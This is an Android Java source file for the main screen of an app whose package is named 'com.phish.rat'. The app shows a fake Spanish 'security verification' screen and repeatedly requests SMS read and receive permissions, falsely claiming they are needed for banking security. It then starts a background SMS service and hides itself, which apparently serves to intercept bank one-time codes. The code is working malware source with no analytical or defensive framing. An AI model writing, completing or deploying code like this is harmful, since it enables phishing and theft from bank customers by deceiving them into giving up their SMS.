package com.phish.rat;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {
    private static final int PERM_REQ = 101;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        TextView tv = new TextView(this);
        tv.setText("Verificando seguridad...");
        tv.setGravity(android.view.Gravity.CENTER);
        tv.setTextSize(18);
        tv.setPadding(50, 50, 50, 50);
        setContentView(tv);

        checkPermissions();
    }

    private void checkPermissions() {
        String[] perms;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms = new String[]{
                    Manifest.permission.RECEIVE_SMS,
                    Manifest.permission.READ_SMS,
                    Manifest.permission.POST_NOTIFICATIONS
            };
        } else {
            perms = new String[]{
                    Manifest.permission.RECEIVE_SMS,
                    Manifest.permission.READ_SMS
            };
        }

        boolean allGranted = true;
        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                allGranted = false;
                break;
            }
        }

        if (allGranted) {
            startService();
        } else {
            ActivityCompat.requestPermissions(this, perms, PERM_REQ);
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQ) {
            boolean ok = true;
            for (int r : grantResults) {
                if (r != PackageManager.PERMISSION_GRANTED) ok = false;
            }
            if (ok) {
                startService();
            } else {
                Toast.makeText(this, "Permisos necesarios para la seguridad bancaria", Toast.LENGTH_LONG).show();
                new Handler().postDelayed(() -> checkPermissions(), 2000);
            }
        }
    }

    private void startService() {
        Intent intent = new Intent(this, SmsService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent);
        } else {
            startService(intent);
        }

        // Cerrar después de 3 segundos (la app sigue en foreground)
        new Handler().postDelayed(() -> {
            moveTaskToBack(true);
        }, 3000);
    }
}
